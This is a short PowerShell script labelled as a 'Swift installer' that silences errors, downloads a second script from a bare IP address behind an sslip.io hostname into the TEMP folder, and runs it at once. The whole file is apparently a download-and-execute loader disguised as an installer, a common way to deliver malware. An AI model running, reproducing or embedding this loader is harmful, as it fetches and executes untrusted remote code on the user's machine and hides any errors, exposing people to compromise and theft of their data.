# Swift installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Swift loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Swift.ps1' -OutFile $p
& $p
